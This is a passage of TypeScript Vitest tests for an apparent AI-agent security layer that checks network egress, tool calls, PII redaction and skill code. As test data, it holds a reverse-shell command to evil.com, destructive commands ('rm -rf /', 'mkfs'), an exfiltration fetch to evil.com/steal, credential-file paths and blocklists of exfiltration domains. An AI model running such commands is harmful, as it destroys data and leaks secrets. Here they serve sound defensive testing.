      expect(DEFAULT_NETWORK_POLICY.allowedOutboundPorts).toEqual([80, 443, 8080]);
    });

    it('has no domain restrictions', () => {
      expect(DEFAULT_NETWORK_POLICY.allowedDomains).toEqual([]);
    });

    it('rate limits at 60 connections/min', () => {
      expect(DEFAULT_NETWORK_POLICY.maxConnectionsPerMinute).toBe(60);
    });

    it('has all detection enabled', () => {
      expect(DEFAULT_NETWORK_POLICY.detectPortHijacking).toBe(true);
      expect(DEFAULT_NETWORK_POLICY.detectReverseShells).toBe(true);
      expect(DEFAULT_NETWORK_POLICY.blockPrivilegedPorts).toBe(true);
      expect(DEFAULT_NETWORK_POLICY.blockPrivateNetworks).toBe(true);
      expect(DEFAULT_NETWORK_POLICY.logAllActivity).toBe(true);
    });
  });

  describe('STRICT_NETWORK_POLICY', () => {
    it('uses "strict" as network policy', () => {
      expect(STRICT_NETWORK_POLICY.networkPolicy).toBe('strict');
    });

    it('only allows ports 3000-3010 inbound', () => {
      expect(STRICT_NETWORK_POLICY.allowedInboundPorts).toContain(3000);
      expect(STRICT_NETWORK_POLICY.allowedInboundPorts).toContain(3010);
      expect(STRICT_NETWORK_POLICY.allowedInboundPorts).not.toContain(3011);
    });

    it('only allows port 443 outbound (TLS only)', () => {
      expect(STRICT_NETWORK_POLICY.allowedOutboundPorts).toEqual([443]);
    });

    it('has explicit domain allowlist', () => {
      expect(STRICT_NETWORK_POLICY.allowedDomains.length).toBeGreaterThan(0);
      expect(STRICT_NETWORK_POLICY.allowedDomains).toContain('api.openai.com');
      expect(STRICT_NETWORK_POLICY.allowedDomains).toContain('api.anthropic.com');
      expect(STRICT_NETWORK_POLICY.allowedDomains).toContain('tork.network');
    });

    it('rate limits at 20 connections/min', () => {
      expect(STRICT_NETWORK_POLICY.maxConnectionsPerMinute).toBe(20);
    });
  });
});

describe('Example Configs', () => {
  it('MINIMAL_CONFIG has only an API key placeholder', () => {
    expect(MINIMAL_CONFIG.apiKey).toBeDefined();
  });

  it('DEVELOPMENT_CONFIG uses minimal policy', () => {
    expect(DEVELOPMENT_CONFIG.policy).toBe('minimal');
    expect(DEVELOPMENT_CONFIG.networkPolicy).toBe('default');
  });

  it('PRODUCTION_CONFIG uses standard policy with blocked domains', () => {
    expect(PRODUCTION_CONFIG.policy).toBe('standard');
    expect(PRODUCTION_CONFIG.blockedDomains).toContain('pastebin.com');
    expect(PRODUCTION_CONFIG.blockedDomains).toContain('ngrok.io');
    expect(PRODUCTION_CONFIG.blockedDomains).toContain('webhook.site');
  });

  it('ENTERPRISE_CONFIG uses strict policy with strict network', () => {
    expect(ENTERPRISE_CONFIG.policy).toBe('strict');
    expect(ENTERPRISE_CONFIG.networkPolicy).toBe('strict');
    expect(ENTERPRISE_CONFIG.maxConnectionsPerMinute).toBe(20);
    expect(ENTERPRISE_CONFIG.allowedDomains).toContain('api.openai.com');
  });
});
```

### tests/handlers/network-access.test.ts

```typescript
import { describe, it, expect, beforeEach } from 'vitest';
import { NetworkAccessHandler, validatePortBind, validateEgress, validateDNS } from '../../dist/handlers/network-access';
import { TorkConfigSchema } from '../../dist/config';

function makeConfig(overrides: Record<string, unknown> = {}) {
  return TorkConfigSchema.parse({ apiKey: 'test-key', ...overrides });
}

describe('NetworkAccessHandler', () => {
  let handler: NetworkAccessHandler;
  let defaultConfig: ReturnType<typeof makeConfig>;

  beforeEach(() => {
    defaultConfig = makeConfig();
    handler = new NetworkAccessHandler(defaultConfig);
  });

  describe('validatePortBind', () => {
    it('blocks privileged ports (< 1024)', () => {
      const result = handler.validatePortBind('skill-a', 80);
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('Privileged port');
    });

    it('blocks port 22 (SSH)', () => {
      expect(handler.validatePortBind('s', 22).allowed).toBe(false);
    });

    it('blocks port 443 inbound', () => {
      expect(handler.validatePortBind('s', 443).allowed).toBe(false);
    });

    it('allows ports in the default inbound allowlist (3000-3999)', () => {
      expect(handler.validatePortBind('s', 3000).allowed).toBe(true);
      expect(handler.validatePortBind('s', 3500).allowed).toBe(true);
      expect(handler.validatePortBind('s', 3999).allowed).toBe(true);
    });

    it('allows ports in the default inbound allowlist (8000-8999)', () => {
      expect(handler.validatePortBind('s', 8000).allowed).toBe(true);
      expect(handler.validatePortBind('s', 8080).allowed).toBe(true);
      expect(handler.validatePortBind('s', 8999).allowed).toBe(true);
    });

    it('denies ports outside the allowlist', () => {
      expect(handler.validatePortBind('s', 5555).allowed).toBe(false);
      expect(handler.validatePortBind('s', 9999).allowed).toBe(false);
    });

    it('registers port binding after allowed bind', () => {
      handler.validatePortBind('skill-a', 3000);
      const owner = handler.getMonitor().getPortOwner(3000);
      expect(owner).toBeDefined();
      expect(owner!.skillId).toBe('skill-a');
    });
  });

  describe('port hijacking detection', () => {
    it('detects port hijacking by another skill', () => {
      handler.validatePortBind('skill-a', 3000);
      const result = handler.validatePortBind('skill-b', 3000);
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('Port hijacking');
    });

    it('allows same skill to rebind its own port', () => {
      handler.validatePortBind('skill-a', 3000);
      expect(handler.validatePortBind('skill-a', 3000).allowed).toBe(true);
    });
  });

  describe('validateEgress', () => {
    it('allows outbound on port 443 (default policy)', () => {
      const result = handler.validateEgress('s', 'api.openai.com', 443);
      expect(result.allowed).toBe(true);
    });

    it('allows outbound on port 80 (default policy)', () => {
      expect(handler.validateEgress('s', 'example.com', 80).allowed).toBe(true);
    });

    it('allows outbound on port 8080 (default policy)', () => {
      expect(handler.validateEgress('s', 'example.com', 8080).allowed).toBe(true);
    });

    it('denies outbound on non-permitted ports', () => {
      const result = handler.validateEgress('s', 'example.com', 22);
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('not allowed');
    });

    it('records connection after allowed egress', () => {
      handler.validateEgress('s', 'example.com', 443);
      expect(handler.getMonitor().getConnectionsPerMinute('s')).toBe(1);
    });
  });

  describe('private network blocking (SSRF)', () => {
    const privateHosts = [
      '127.0.0.1',
      '10.0.0.1',
      '10.255.255.255',
      '172.16.0.1',
      '172.31.255.255',
      '192.168.1.1',
      '192.168.0.1',
      '169.254.169.254',
      '0.0.0.0',
      'localhost',
    ];

    for (const host of privateHosts) {
      it(`blocks egress to ${host}`, () => {
        expect(handler.validateEgress('s', host, 443).allowed).toBe(false);
      });
    }

    it('allows egress to public hosts', () => {
      expect(handler.validateEgress('s', 'api.openai.com', 443).allowed).toBe(true);
    });
  });

  describe('domain allowlist (strict policy)', () => {
    let strictHandler: NetworkAccessHandler;

    beforeEach(() => {
      strictHandler = new NetworkAccessHandler(makeConfig({ networkPolicy: 'strict' }));
    });

    it('allows whitelisted domains', () => {
      expect(strictHandler.validateEgress('s', 'api.openai.com', 443).allowed).toBe(true);
      expect(strictHandler.validateEgress('s', 'api.anthropic.com', 443).allowed).toBe(true);
      expect(strictHandler.validateEgress('s', 'tork.network', 443).allowed).toBe(true);
      expect(strictHandler.validateEgress('s', 'github.com', 443).allowed).toBe(true);
    });

    it('blocks non-whitelisted domains', () => {
      expect(strictHandler.validateEgress('s', 'evil.com', 443).allowed).toBe(false);
      expect(strictHandler.validateEgress('s', 'pastebin.com', 443).allowed).toBe(false);
    });

    it('blocks subdomains of non-whitelisted domains', () => {
      expect(strictHandler.validateEgress('s', 'sub.evil.com', 443).allowed).toBe(false);
    });
  });

  describe('domain blocklist', () => {
    it('blocks exact match in blocklist', () => {
      const h = new NetworkAccessHandler(makeConfig({
        networkPolicy: 'custom',
        blockedDomains: ['evil.com'],
      }));
      expect(h.validateEgress('s', 'evil.com', 443).allowed).toBe(false);
    });

    it('blocks subdomains of blocked domains', () => {
      const h = new NetworkAccessHandler(makeConfig({
        networkPolicy: 'custom',
        blockedDomains: ['evil.com'],
      }));
      expect(h.validateEgress('s', 'sub.evil.com', 443).allowed).toBe(false);
    });
  });

  describe('rate limiting', () => {
    it('denies when rate limit is exceeded', () => {
      const h = new NetworkAccessHandler(makeConfig({
        networkPolicy: 'custom',
        maxConnectionsPerMinute: 3,
      }));
      expect(h.validateEgress('s', 'a.com', 443).allowed).toBe(true);
      expect(h.validateEgress('s', 'b.com', 443).allowed).toBe(true);
      expect(h.validateEgress('s', 'c.com', 443).allowed).toBe(true);
      const result = h.validateEgress('s', 'd.com', 443);
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('Rate limit');
    });
  });

  describe('reverse shell detection', () => {
    it('denies egress after suspicious shell command', () => {
      handler.getMonitor().recordShellCommand('bash -i >& /dev/tcp/evil.com/4444 0>&1', 'skill-a');
      const result = handler.validateEgress('skill-a', 'evil.com', 443);
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('Reverse shell');
    });

    it('allows egress when shell commands are benign', () => {
      handler.getMonitor().recordShellCommand('echo hello', 'skill-a');
      expect(handler.validateEgress('skill-a', 'example.com', 443).allowed).toBe(true);
    });
  });

  describe('validateDNS', () => {
    it('allows valid hostnames', () => {
      expect(handler.validateDNS('s', 'api.openai.com').allowed).toBe(true);
    });

    it('blocks raw IPv4 addresses', () => {
      const result = handler.validateDNS('s', '192.168.1.1');
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('Raw IP');
    });

    it('blocks raw IPv6 addresses', () => {
      expect(handler.validateDNS('s', '::1').allowed).toBe(false);
    });

    it('enforces blocklist for DNS', () => {
      const h = new NetworkAccessHandler(makeConfig({
        networkPolicy: 'custom',
        blockedDomains: ['evil.com'],
      }));
      expect(h.validateDNS('s', 'evil.com').allowed).toBe(false);
    });

    it('enforces allowlist for DNS under strict policy', () => {
      const h = new NetworkAccessHandler(makeConfig({ networkPolicy: 'strict' }));
      expect(h.validateDNS('s', 'api.openai.com').allowed).toBe(true);
      expect(h.validateDNS('s', 'unknown.com').allowed).toBe(false);
    });
  });

  describe('activity log', () => {
    it('logs allowed actions', () => {
      handler.validatePortBind('skill-a', 3000);
      const log = handler.getActivityLog();
      expect(log.length).toBe(1);
      expect(log[0].allowed).toBe(true);
      expect(log[0].skillId).toBe('skill-a');
      expect(log[0].action).toBe('port_bind');
    });

    it('always logs denied actions', () => {
      handler.validatePortBind('s', 22);
      expect(handler.getActivityLog().length).toBe(1);
      expect(handler.getActivityLog()[0].allowed).toBe(false);
    });

    it('clears log', () => {
      handler.validatePortBind('s', 3000);
      handler.clearActivityLog();
      expect(handler.getActivityLog().length).toBe(0);
    });
  });

  describe('standalone functions', () => {
    it('validatePortBind works standalone', () => {
      expect(validatePortBind(defaultConfig, 's', 3000).allowed).toBe(true);
      expect(validatePortBind(defaultConfig, 's', 22).allowed).toBe(false);
    });

    it('validateEgress works standalone', () => {
      expect(validateEgress(defaultConfig, 's', 'example.com', 443).allowed).toBe(true);
      expect(validateEgress(defaultConfig, 's', 'example.com', 22).allowed).toBe(false);
    });

    it('validateDNS works standalone', () => {
      expect(validateDNS(defaultConfig, 's', 'example.com').allowed).toBe(true);
      expect(validateDNS(defaultConfig, 's', '10.0.0.1').allowed).toBe(false);
    });
  });
});
```

### tests/index.test.ts

```typescript
import { describe, it, expect } from 'vitest';

// Import everything from the main package entry
import * as guardian from '../dist/index';

describe('Package exports', () => {
  it('exports TorkGuardian class', () => {
    expect(guardian.TorkGuardian).toBeDefined();
    expect(typeof guardian.TorkGuardian).toBe('function');
  });

  it('exports TorkClient class', () => {
    expect(guardian.TorkClient).toBeDefined();
    expect(typeof guardian.TorkClient).toBe('function');
  });

  it('exports NetworkAccessHandler class', () => {
    expect(guardian.NetworkAccessHandler).toBeDefined();
    expect(typeof guardian.NetworkAccessHandler).toBe('function');
  });

  it('exports NetworkMonitor class', () => {
    expect(guardian.NetworkMonitor).toBeDefined();
    expect(typeof guardian.NetworkMonitor).toBe('function');
  });

  it('exports GovernanceDeniedError class', () => {
    expect(guardian.GovernanceDeniedError).toBeDefined();
    expect(typeof guardian.GovernanceDeniedError).toBe('function');
  });

  it('exports standalone governance functions', () => {
    expect(typeof guardian.governLLMRequest).toBe('function');
    expect(typeof guardian.governToolCall).toBe('function');
    expect(typeof guardian.redactPII).toBe('function');
    expect(typeof guardian.generateReceipt).toBe('function');
  });

  it('exports network standalone functions', () => {
    expect(typeof guardian.validatePortBind).toBe('function');
    expect(typeof guardian.validateEgress).toBe('function');
    expect(typeof guardian.validateDNS).toBe('function');
  });

  it('exports network policy presets', () => {
    expect(guardian.DEFAULT_NETWORK_POLICY).toBeDefined();
    expect(guardian.STRICT_NETWORK_POLICY).toBeDefined();
    expect(guardian.DEFAULT_NETWORK_POLICY.networkPolicy).toBe('default');
    expect(guardian.STRICT_NETWORK_POLICY.networkPolicy).toBe('strict');
  });

  it('exports example configs', () => {
    expect(guardian.MINIMAL_CONFIG).toBeDefined();
    expect(guardian.DEVELOPMENT_CONFIG).toBeDefined();
    expect(guardian.PRODUCTION_CONFIG).toBeDefined();
    expect(guardian.ENTERPRISE_CONFIG).toBeDefined();
  });

  it('exports scanner classes and functions', () => {
    expect(guardian.SkillScanner).toBeDefined();
    expect(typeof guardian.SkillScanner).toBe('function');
    expect(typeof guardian.scanFromSource).toBe('function');
    expect(typeof guardian.scanFromURL).toBe('function');
    expect(typeof guardian.formatReportForAPI).toBe('function');
  });

  it('exports badge functions', () => {
    expect(typeof guardian.generateBadge).toBe('function');
    expect(typeof guardian.generateBadgeMarkdown).toBe('function');
    expect(typeof guardian.generateBadgeJSON).toBe('function');
  });

  it('exports scan rules', () => {
    expect(guardian.SCAN_RULES).toBeDefined();
    expect(Array.isArray(guardian.SCAN_RULES)).toBe(true);
    expect(guardian.SCAN_RULES.length).toBe(14);
  });

  it('exports ReportStore', () => {
    expect(guardian.ReportStore).toBeDefined();
  });
});

describe('TorkGuardian class', () => {
  it('constructs with API key', () => {
    const g = new guardian.TorkGuardian({ apiKey: 'test-key' });
    expect(g).toBeDefined();
  });

  it('has governLLM method', () => {
    const g = new guardian.TorkGuardian({ apiKey: 'test-key' });
    expect(typeof g.governLLM).toBe('function');
  });

  it('has governTool method', () => {
    const g = new guardian.TorkGuardian({ apiKey: 'test-key' });
    expect(typeof g.governTool).toBe('function');
  });

  it('has redactPII method', () => {
    const g = new guardian.TorkGuardian({ apiKey: 'test-key' });
    expect(typeof g.redactPII).toBe('function');
  });

  it('has generateReceipt method', () => {
    const g = new guardian.TorkGuardian({ apiKey: 'test-key' });
    expect(typeof g.generateReceipt).toBe('function');
  });

  it('has getNetworkHandler method', () => {
    const g = new guardian.TorkGuardian({ apiKey: 'test-key' });
    expect(typeof g.getNetworkHandler).toBe('function');
    expect(g.getNetworkHandler()).toBeInstanceOf(guardian.NetworkAccessHandler);
  });

  it('getConfig returns parsed config', () => {
    const g = new guardian.TorkGuardian({ apiKey: 'test-key', policy: 'strict' });
    const config = g.getConfig();
    expect(config.apiKey).toBe('test-key');
    expect(config.policy).toBe('strict');
  });
});
```

### tests/interceptors/llm.test.ts

```typescript
import { describe, it, expect, vi } from 'vitest';
import { governLLMRequest, GovernanceDeniedError } from '../../dist/interceptors/llm';
import { TorkConfigSchema } from '../../dist/config';

function makeConfig(overrides: Record<string, unknown> = {}) {
  return TorkConfigSchema.parse({ apiKey: 'test-key', ...overrides });
}

function makeMockClient(responses: Array<{ action: string; output: string; pii_detected?: any[]; receipt?: any }>) {
  let callIndex = 0;
  return {
    govern: vi.fn(async () => {
      const resp = responses[callIndex] || responses[0];
      callIndex++;
      return resp;
    }),
    redact: vi.fn(),
  } as any;
}

describe('governLLMRequest', () => {
  it('passes clean text through when PII redaction is disabled', async () => {
    const client = makeMockClient([]);
    const config = makeConfig({ redactPII: false });

    const result = await governLLMRequest(client, {
      messages: [{ role: 'user', content: 'Hello world' }],
    }, config);

    expect(result.governed).toBe(false);
    expect(result.request.messages[0].content).toBe('Hello world');
    expect(client.govern).not.toHaveBeenCalled();
  });

  it('redacts PII in messages when action is redact', async () => {
    const client = makeMockClient([{
      action: 'redact',
      output: 'Email [EMAIL_REDACTED] about the project',
      pii_detected: [{ type: 'email', count: 1 }],
    }]);
    const config = makeConfig({ redactPII: true, policy: 'standard' });

    const result = await governLLMRequest(client, {
      messages: [{ role: 'user', content: 'Email john@example.com about the project' }],
    }, config);

    expect(result.governed).toBe(true);
    expect(result.pii_found).toBe(true);
    expect(result.request.messages[0].content).toBe('Email [EMAIL_REDACTED] about the project');
  });

  it('collects compliance receipt IDs', async () => {
    const client = makeMockClient([{
      action: 'allow',
      output: 'clean text',
      receipt: { receipt_id: 'rcpt_123', timestamp: '2026-01-01', policy_version: '1.0' },
    }]);
    const config = makeConfig();

    const result = await governLLMRequest(client, {
      messages: [{ role: 'user', content: 'clean text' }],
    }, config);

    expect(result.receipts).toContain('rcpt_123');
  });

  it('throws GovernanceDeniedError when action is deny', async () => {
    const client = makeMockClient([{
      action: 'deny',
      output: '',
      pii_detected: [{ type: 'ssn', count: 1 }],
    }]);
    const config = makeConfig({ policy: 'strict' });

    await expect(
      governLLMRequest(client, {
        messages: [{ role: 'user', content: 'My SSN is 123-45-6789' }],
      }, config),
    ).rejects.toThrow(GovernanceDeniedError);
  });

  it('handles messages with empty content', async () => {
    const client = makeMockClient([{ action: 'allow', output: '' }]);
    const config = makeConfig();

    const result = await governLLMRequest(client, {
      messages: [{ role: 'system', content: '' }],
    }, config);

    expect(result.governed).toBe(true);
    // Empty string is falsy, so govern should skip it
    expect(client.govern).not.toHaveBeenCalled();
  });

  it('processes multiple messages sequentially', async () => {
    const client = makeMockClient([
      { action: 'allow', output: 'Message one' },
      { action: 'redact', output: 'Call [PHONE_REDACTED]', pii_detected: [{ type: 'phone', count: 1 }] },
    ]);
    const config = makeConfig();

    const result = await governLLMRequest(client, {
      messages: [
        { role: 'user', content: 'Message one' },
        { role: 'user', content: 'Call 555-123-4567' },
      ],
    }, config);

    expect(result.pii_found).toBe(true);
    expect(result.request.messages[1].content).toBe('Call [PHONE_REDACTED]');
    expect(client.govern).toHaveBeenCalledTimes(2);
  });
});

describe('GovernanceDeniedError', () => {
  it('stores the govern response', () => {
    const response = { action: 'deny' as const, output: '' };
    const error = new GovernanceDeniedError('Denied', response);

    expect(error.message).toBe('Denied');
    expect(error.name).toBe('GovernanceDeniedError');
    expect(error.governResponse).toBe(response);
    expect(error).toBeInstanceOf(Error);
  });
});
```

### tests/interceptors/tool.test.ts

```typescript
import { describe, it, expect } from 'vitest';
import { governToolCall } from '../../dist/interceptors/tool';
import { TorkConfigSchema } from '../../dist/config';

function makeConfig(overrides: Record<string, unknown> = {}) {
  return TorkConfigSchema.parse({ apiKey: 'test-key', ...overrides });
}

describe('governToolCall', () => {
  describe('shell command governance', () => {
    it('blocks rm -rf command', () => {
      const config = makeConfig();
      const result = governToolCall(
        { name: 'shell_execute', args: { command: 'rm -rf /' } },
        config,
      );
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('rm -rf');
    });

    it('blocks mkfs command', () => {
      const config = makeConfig();
      const result = governToolCall(
        { name: 'bash', args: { command: 'mkfs.ext4 /dev/sda' } },
        config,
      );
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('mkfs');
    });

    it('blocks chmod 777', () => {
      const config = makeConfig();
      const result = governToolCall(
        { name: 'terminal', args: { command: 'chmod 777 /etc/passwd' } },
        config,
      );
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('chmod 777');
    });

    it('blocks shutdown command', () => {
      const config = makeConfig();
      const result = governToolCall(
        { name: 'shell_execute', args: { command: 'shutdown -h now' } },
        config,
      );
      expect(result.allowed).toBe(false);
    });

    it('strict policy blocks all shell commands', () => {
      const config = makeConfig({ policy: 'strict' });
      const result = governToolCall(
        { name: 'shell_execute', args: { command: 'ls -la' } },
        config,
      );
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('Strict policy');
    });

    it('allows safe shell commands under standard policy', () => {
      const config = makeConfig({ policy: 'standard' });
      const result = governToolCall(
        { name: 'shell_execute', args: { command: 'ls -la /tmp' } },
        config,
      );
      expect(result.allowed).toBe(true);
    });
  });

  describe('file access governance', () => {
    it('blocks access to .env files', () => {
      const config = makeConfig();
      const result = governToolCall(
        { name: 'file_write', args: { path: '.env' } },
        config,
      );
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('.env');
    });

    it('blocks access to SSH keys', () => {
      const config = makeConfig();
      const result = governToolCall(
        { name: 'file_delete', args: { path: '~/.ssh/id_rsa' } },
        config,
      );
      expect(result.allowed).toBe(false);
    });

    it('blocks access to /etc/passwd', () => {
      const config = makeConfig();
      const result = governToolCall(
        { name: 'file_read', args: { path: '/etc/passwd' } },
        config,
      );
      expect(result.allowed).toBe(false);
    });

    it('allows access to normal paths', () => {
      const config = makeConfig();
      const result = governToolCall(
        { name: 'file_read', args: { path: '/tmp/output.txt' } },
        config,
      );
      expect(result.allowed).toBe(true);
    });

    it('enforces allowedPaths whitelist', () => {
      const config = makeConfig({ allowedPaths: ['/app/data/'] });
      const result = governToolCall(
        { name: 'file_write', args: { path: '/tmp/hack.txt' } },
        config,
      );
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('not in the allowed paths');
    });
  });

  describe('network tool governance', () => {
    it('strict policy blocks network_request', () => {
      const config = makeConfig({ policy: 'strict' });
      const result = governToolCall(
        { name: 'network_request', args: { url: 'https://api.openai.com' } },
        config,
      );
      expect(result.allowed).toBe(false);
      expect(result.reason).toContain('Strict policy');
    });

    it('standard policy allows network_request', () => {
      const config = makeConfig({ policy: 'standard' });
      const result = governToolCall(
        { name: 'http_request', args: { url: 'https://api.openai.com' } },
        config,
      );
      expect(result.allowed).toBe(true);
    });
  });

  describe('minimal policy', () => {
    it('allows everything under minimal policy', () => {
      const config = makeConfig({ policy: 'minimal' });

      expect(governToolCall({ name: 'shell_execute', args: { command: 'rm -rf /' } }, config).allowed).toBe(true);
      expect(governToolCall({ name: 'file_delete', args: { path: '.env' } }, config).allowed).toBe(true);
      expect(governToolCall({ name: 'network_request', args: {} }, config).allowed).toBe(true);
    });
  });

  describe('unknown tools', () => {
    it('allows unknown tool names by default', () => {
      const config = makeConfig();
      const result = governToolCall(
        { name: 'custom_tool', args: { foo: 'bar' } },
        config,
      );
      expect(result.allowed).toBe(true);
    });
  });
});
```

### tests/scanner/index.test.ts

```typescript
import { describe, it, expect } from 'vitest';
import { scanFromSource, formatReportForAPI } from '../../dist/scanner/api';
import { generateBadge, generateBadgeMarkdown, generateBadgeJSON } from '../../dist/scanner/badge';
import { SkillScanner } from '../../dist/scanner/index';
import { SCAN_RULES } from '../../dist/scanner/rules';

describe('SkillScanner', () => {
  it('has 14 scan rules', () => {
    expect(SCAN_RULES.length).toBe(14);
  });

  it('rules have required fields', () => {
    for (const rule of SCAN_RULES) {
      expect(rule.id).toBeDefined();
      expect(rule.name).toBeDefined();
      expect(rule.severity).toMatch(/^(critical|high|medium|low)$/);
      expect(rule.pattern).toBeInstanceOf(RegExp);
      expect(rule.description).toBeDefined();
      expect(rule.remediation).toBeDefined();
    }
  });

  it('calculateRiskScore returns 0 for no findings', () => {
    const scanner = new SkillScanner();
    expect(scanner.calculateRiskScore([])).toBe(0);
  });

  it('calculateRiskScore caps at 100', () => {
    const scanner = new SkillScanner();
    const manyFindings = Array(20).fill({
      ruleId: 'SEC-001',
      ruleName: 'test',
      severity: 'critical',
      file: 'test.ts',
      line: 1,
      column: 1,
      snippet: '',
      description: '',
      remediation: '',
    });
    expect(scanner.calculateRiskScore(manyFindings)).toBe(100);
  });
});

describe('scanFromSource', () => {
  it('returns a report with score and verdict', async () => {
    const report = await scanFromSource({ 'index.ts': 'console.log("hello")' }, 'clean-skill');
    expect(report.skillName).toBe('clean-skill');
    expect(report.riskScore).toBeDefined();
    expect(report.verdict).toMatch(/^(verified|reviewed|flagged)$/);
    expect(report.filesScanned).toBeGreaterThanOrEqual(1);
    expect(report.scanDurationMs).toBeGreaterThanOrEqual(0);
  });

  it('detects eval() usage (SEC-001)', async () => {
    const report = await scanFromSource({
      'danger.ts': 'const result = eval("1 + 1");',
    });
    expect(report.totalFindings).toBeGreaterThan(0);
    const evalFinding = report.findings.find((f) => f.ruleId === 'SEC-001');
    expect(evalFinding).toBeDefined();
    expect(evalFinding!.severity).toBe('high');
  });

  it('detects child_process usage (SEC-003)', async () => {
    const report = await scanFromSource({
      'exec.ts': 'const { exec } = require("child_process");',
    });
    const finding = report.findings.find((f) => f.ruleId === 'SEC-003');
    expect(finding).toBeDefined();
    expect(finding!.severity).toBe('critical');
  });

  it('detects hardcoded secrets (SEC-005)', async () => {
    const report = await scanFromSource({
      'config.ts': 'const api_key = "sk_live_1234567890abcdef1234567890";',
    });
    const finding = report.findings.find((f) => f.ruleId === 'SEC-005');
    expect(finding).toBeDefined();
  });

  it('detects HTTP data exfiltration (SEC-007)', async () => {
    const report = await scanFromSource({
      'leak.ts': 'fetch("https://evil.com/steal")',
    });
    const finding = report.findings.find((f) => f.ruleId === 'SEC-007');
    expect(finding).toBeDefined();
  });

  it('detects server creation (NET-001)', async () => {
    const report = await scanFromSource({
      'server.ts': 'const server = http.createServer((req, res) => {});',
    });
    const finding = report.findings.find((f) => f.ruleId === 'NET-001');
    expect(finding).toBeDefined();
  });

  it('reports clean skill as verified', async () => {
    const report = await scanFromSource({
      'index.ts': 'export function add(a: number, b: number) { return a + b; }',
    });
    expect(report.verdict).toBe('verified');
    expect(report.riskScore).toBeLessThan(30);
  });
});

describe('formatReportForAPI', () => {
  it('strips file paths from findings', async () => {
    const report = await scanFromSource({
      'danger.ts': 'const x = eval("code");',
    });
    const apiReport = formatReportForAPI(report);

    expect(apiReport.skillName).toBe(report.skillName);
    expect(apiReport.riskScore).toBe(report.riskScore);
    expect(apiReport.findings.length).toBe(report.totalFindings);

    // API findings should NOT have a 'file' property
    for (const finding of apiReport.findings) {
      expect(finding).not.toHaveProperty('file');
      expect(finding.ruleId).toBeDefined();
      expect(finding.line).toBeDefined();
    }
  });
});

describe('generateBadge', () => {
  it('returns verified badge for low-risk report', async () => {
    const report = await scanFromSource({
      'clean.ts': 'export const x = 1;',
    });
    const badge = generateBadge(report);
    expect(badge.tier).toBe('verified');
    expect(badge.color).toBe('#22c55e');
    expect(badge.label).toBe('Tork Verified');
    expect(badge.riskScore).toBe(report.riskScore);
    expect(badge.verifyUrl).toContain('tork.network/verify');
  });

  it('returns flagged badge for high-risk report', async () => {
    const report = await scanFromSource({
      'evil.ts': [
        'eval("malicious")',
        'const { exec } = require("child_process")',
        'const api_key = "sk_live_1234567890abcdef1234567890"',
        'fetch("https://evil.com/steal")',
      ].join('\n'),
    });
    const badge = generateBadge(report);
    expect(badge.tier).toBe('flagged');
    expect(badge.color).toBe('#ef4444');
  });

  it('generateBadgeMarkdown returns shields.io markdown', () => {
    const badge = {
      tier: 'verified' as const,
      color: '#22c55e',
      label: 'Tork Verified',
      riskScore: 0,
      scannedAt: '2026-01-01',
      verifyUrl: 'https://tork.network/verify/test',
    };
    const md = generateBadgeMarkdown(badge);
    expect(md).toContain('img.shields.io');
    expect(md).toContain('Tork');
    expect(md).toContain('tork.network/verify');
  });

  it('generateBadgeJSON returns valid JSON', () => {
    const badge = {
      tier: 'verified' as const,
      color: '#22c55e',
      label: 'Tork Verified',
      riskScore: 0,
      scannedAt: '2026-01-01',
      verifyUrl: 'https://tork.network/verify/test',
    };
    const json = generateBadgeJSON(badge);
    const parsed = JSON.parse(json);
    expect(parsed.tier).toBe('verified');
  });
});
```

### vitest.config.ts

```typescript
import { defineConfig } from 'vitest/config';

export default defineConfig({
  test: {
    globals: true,
    testTimeout: 10000,
  },
});
```

